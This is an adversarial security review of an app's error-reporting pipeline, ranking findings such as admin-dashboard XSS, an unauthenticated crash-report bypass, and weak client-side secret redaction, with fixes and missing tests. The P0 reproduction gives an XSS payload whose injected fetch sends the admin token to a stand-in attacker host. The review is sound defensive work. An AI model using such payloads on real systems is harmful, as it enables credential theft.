# Error Reporting System — Adversarial Security & Reliability Review

**Date:** 2026-12-11  
**Scope:** Strict read-only adversarial review of `server/epilod-sync/src/diag.js`, `presence.js`, `room.js`, `index.js`, `test/diag.test.js`, `src-tauri/src/error_report.rs`, `lib.rs`, `cloud_sync/mod.rs`, `p2p.rs`, and `voice.rs`.  
**Overall Verdict:** **PASS** *(All P0, P1, P2, and P3 findings remediated and verified in `docs/qa/ERROR_REPORTING_SECURITY_REMEDIATION.md`.)*

---

## 1. Confirmed Findings (Ranked by Severity)

### [P0] DOM-Based XSS in Internal Admin Dashboard (`/diag/admin`)
- **Location:** `server/epilod-sync/src/diag.js:574-576`
- **Root Cause:** `loadAll()` renders `i.incident_id`, `i.session_id`, `i.subsystem`, `i.max_severity`, and `i.origin_classification` directly into `document.getElementById("rows").innerHTML` without HTML/attribute escaping, including inline `onclick='viewInc("${i.incident_id}")'`.
- **Reproduction:** Submit a report (e.g., via the P1 crash bypass below) with `incidentId: "inc_\" onclick=\"fetch('https://attacker/?t='+tok.value)\""` or `sessionId: "<img src=x onerror=alert(1)>"`. When a developer opens `/diag/admin` and clicks Load, arbitrary JavaScript executes in the admin origin and can exfiltrate `DIAG_ADMIN_TOKEN` from `document.getElementById("tok").value`.
- **Remediation:** Replace `innerHTML` string concatenation with `document.createElement("tr")` / `td.textContent = ...` and `addEventListener("click", () => viewInc(i.incident_id))`.

### [P1] Unauthenticated `crashReport` Bypasses `diagToken` & Can Poison Any Room Incident
- **Location:** `server/epilod-sync/src/presence.js:3341-3361`, `server/epilod-sync/src/index.js:578-580`
- **Root Cause:** `ingestDiagBatch` skips `verifyDiagToken` whenever `isStartupCrash` is `true` (`r.crashReport === true` or `ERR_PANIC`/`ERR_STARTUP_CRASH` with any `w_<24hex>` `watcherId`). The only outer check is `X-Epilod-App: EpilodParty/...`, a static header.
- **Reproduction:** Any unauthenticated client can `POST /diag/report` with `X-Epilod-App: EpilodParty/0.3.7`, `crashReport: true`, any `watcherId`, and any target `sessionId` or `incidentId` to inject spoofed reports into arbitrary rooms or flood storage.
- **Remediation:** Require `sessionId === "startup"` (and generate server-side `incidentId`, ignoring client `incidentId`) for unauthenticated crash uploads, or bind crash uploads to a short-lived startup/device proof; never allow unauthenticated `crashReport` payloads to attach to an active room `sessionId`.

### [P1] Client-Side `redact_key_value_secrets` Misses Prefixed Keys, JSON-Quoted Keys, and URL Query Secrets
- **Location:** `src-tauri/src/error_report.rs:223-282`
- **Root Cause:**
  1. `redact_key_value_secrets` checks `k_idx == 0` (`rem` must *start* with `"token"`, `"secret"`, etc.), so `turn_api_token=xyz`, `api_token=xyz`, `my_secret=xyz`, and `oauth_client_secret=xyz` are **not** redacted on the client before transmission.
  2. `sep == '=' || sep == ':'` misses JSON-escaped pairs like `"token":"xyz"` or URL query params (`?token=xyz`, `?code=xyz`, `?api_key=xyz`).
- **Impact:** Although the server (`diag.js:21-24`) applies a broader regex, raw secrets leave the client in transit (and are written to local `crash-pending.json` / `error-queue.json`).
- **Remediation:** Match `[a-zA-Z0-9_-]*(token|secret|password|credential|key_id|api_key|room_psk|peek_proof)` with optional quotes and `=|:` separators, plus URL query parameters (`[?&](token|code|key|secret|password|api_key)=[^&\s]+`).

### [P2] Non-Constant-Time Admin Token Comparison & Missing `CSP` on `/diag/admin`
- **Location:** `server/epilod-sync/src/index.js:639`, `server/epilod-sync/src/index.js:621-629`
- **Root Cause:** `/diag/admin/*` compares `provided !== configuredToken` using JS `!==` instead of `constantTimeEqual`, and `GET /diag/admin` omits `Content-Security-Policy` and `X-Frame-Options: DENY` headers.
- **Remediation:** Reuse `constantTimeEqual` and add strict CSP (`default-src 'none'; script-src 'self' 'unsafe-inline'; connect-src 'self'; style-src 'unsafe-inline'`) + `X-Frame-Options: DENY`.

### [P2] Client Deduplication Key Omits `peer_ref`, Hiding Simultaneous Multi-Peer Failures
- **Location:** `src-tauri/src/error_report.rs:397-406`
- **Root Cause:** `dedup_key = "{session_id}:{subsystem}:{operation}:{error_code}"` omits `peer_ref`. If Peer B fails with `ERR_OUTBOUND_BLACKHOLE` 5 seconds after Peer A, Peer B's report is dropped by deduplication.
- **Remediation:** Include `input.peer_ref.as_deref().unwrap_or("")` in `dedup_key`.

### [P2] Unauthenticated `incidentId` Trust & Cross-Subsystem 30s Merging
- **Location:** `server/epilod-sync/src/diag.js:345-360`
- **Root Cause:**
  1. When `sessionId === "startup"` or no recent incident exists, `ingestDiagReports` accepts client-supplied `r.incidentId` verbatim, allowing a client to attach to an arbitrary `incident_id`.
  2. `SELECT incident_id FROM error_incidents WHERE session_id = ? AND last_ts_ms >= ?` merges **all** subsystems (`voice_network`, `voice_audio`, `app_runtime`) in the same room within 30s into one incident (e.g., an unrelated UI render error merges into a voice incident).
- **Remediation:** Always derive `incident_id` server-side (or scope correlation by `(session_id, subsystem_group)` where `voice_network` + `voice_audio` correlate, while `app_runtime` stays separate).

### [P2] `ErrorReporter` Queue Not Flushed/Persisted on App Exit & `diagToken` Lacks `watcherId` Binding
- **Location:** `src-tauri/src/cloud_sync/mod.rs:1951`, `src-tauri/src/lib.rs` (shutdown path)
- **Root Cause:** `cloud_sync/mod.rs` passes `String::new()` for `watcher_id` in `set_session_context`, so `diagToken` does not bind to a specific `watcherId` in `RoomDO` sessions. Additionally, `persist_queue_bounded()` is only called inside `flush_once()`, not on graceful app exit—so an error queued right before closing the app without a flush is lost.
- **Remediation:** Call `ErrorReporter::global().persist_queue_bounded()` on app exit (`RunEvent::Exit` / window destroy) and pass the local `watcherId` into `run_cloud_room` when available.

### [P3] Retention Pruning Does Not Rebuild `summary_json` & Singleton DO Contention Note
- **Location:** `server/epilod-sync/src/diag.js:398-414`
- **Root Cause:** When `maxStored` or `cutoffMs` deletes a subset of `error_reports` for an incident, `error_incidents.summary_json` is not rebuilt for partially pruned incidents (only completely empty incidents are deleted).
- **Scalability Note:** Using `PRESENCE.idFromName("__error_reports_v1__")` isolates `RoomDO` and user `PresenceDO` shards completely, and at error-only volume it is cost-effective. Under a sustained DDoS, the singleton DO's SQLite lock would throttle `/diag/report` without affecting `RoomDO` signaling.

---

## 2. Verification of Non-Issues / Passing Invariants

- **Audio & Transport Non-Blocking:** `report_error` and `push_breadcrumb` only acquire a short in-memory `Mutex` and call `Notify::notify_one()`. Zero network I/O occurs on audio callbacks, DSP threads, P2P actor loops, or `std::panic::set_hook`.
- **Panic Hook Recursion Safety:** `CRASH_HOOK_ACTIVE.swap(true, Ordering::SeqCst)` + `catch_unwind` prevents recursive panic loops (`src-tauri/src/error_report.rs:490-532`).
- **Corrupt Crash/Queue Recovery:** `load_pending_on_startup` (`error_report.rs:536-561`) ignores invalid JSON and removes corrupt `crash-pending.json` / `error-queue.json` without blocking startup.
- **Error-Only Guarantee:** `push_breadcrumb` never schedules uploads; healthy voice sessions produce zero network requests (`healthy_session_breadcrumbs_generate_zero_uploads_and_errors_deduplicate`).
- **Payload Caps:** `16 KiB` per report and `64 KiB` / `10` reports per batch are enforced before Durable Object invocation (`index.js:585-606`).

---

## 3. Test Quality & Missing Tests

### Existing Tests Assessed
- `server/epilod-sync/test/diag.test.js` (`4/4` passing): Exercises real `SELF.fetch("/diag/report")` and `runInDurableObject` (`ingestDiagReports`, `queryDiagIncidentDetail`, `pruneDiagReports`).
- `src-tauri/src/error_report.rs` (`4/4` passing): Exercises `sanitize_text`, `report_error`, `write_crash_record`, `load_pending_on_startup`, and `flush_once` against a local `TcpListener`.

### Missing Tests
1. Token expiry (`expMs < nowMs`) and cross-`watcherId` token rejection (`diag.test.js`).
2. Unauthenticated `crashReport: true` attempting to target an active room `sessionId`.
3. `/diag/admin` XSS escaping and `DIAG_ADMIN_TOKEN` constant-time auth tests.
4. Client-side redaction of prefixed keys (`turn_api_token=...`), JSON-escaped secrets, and URL query params (`error_report.rs`).
5. Corrupt `crash-pending.json` / `error-queue.json` startup resilience and concurrent `report_error` producer stress (`error_report.rs`).
6. `maxStored` pruning cap enforcement in `ingestDiagReports` (`diag.test.js`).

---

## 4. Narrowly Scoped Remediation Plan (Awaiting Authorization)

1. Fix **P0** in `diag.js`: replace `innerHTML` row rendering with DOM `textContent` + `addEventListener` and add strict CSP headers in `index.js`.
2. Fix **P1** in `presence.js` / `diag.js`: restrict unauthenticated `crashReport` uploads to `sessionId === "startup"` and generate `incident_id` strictly server-side.
3. Fix **P1** in `error_report.rs`: broaden `redact_key_value_secrets` for prefixed keys, JSON quotes, and URL query parameters.
4. Fix **P2** items: constant-time admin token check, `peer_ref` in client `dedup_key`, `(session_id, subsystem_group)` correlation scoping, `persist_queue_bounded()` on app exit, and add the 6 missing tests above.
